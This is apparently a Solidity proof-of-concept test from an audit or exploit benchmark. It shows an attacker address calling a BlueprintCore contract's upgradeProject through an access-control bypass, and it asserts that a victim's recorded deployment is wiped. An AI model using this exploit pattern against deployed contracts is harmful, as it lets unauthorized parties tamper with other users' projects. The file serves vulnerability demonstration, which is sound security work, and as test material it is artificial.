// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L09_r1 is ExhibitHarness {
    address internal victim;
    address internal worker;
    address internal attacker;
    bytes32 internal reqId;

    function _setup() private {
        victim = vm.addr(0xB0B);
        worker = vm.addr(0xCAFE);
        attacker = vm.addr(0xBAD);

        vm.prank(victim);
        reqId = blueprint.createProjectIDAndDeploymentRequest(projectId, "base64Proposal", "serverURL");

        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, reqId);

        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setup();

        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(projectId);
        assertEq(beforeList.length, 1, "expected deployment before attack");

        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, projectId);
        bool ok = _bypass("arbitraryUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(projectId);
        assertEq(afterList.length, 0, "deployment not reset");

        // proof still exists but project no longer references it
        assertEq(blueprint.getDeploymentProof(reqId), "proof", "proof should still exist");
    }
}
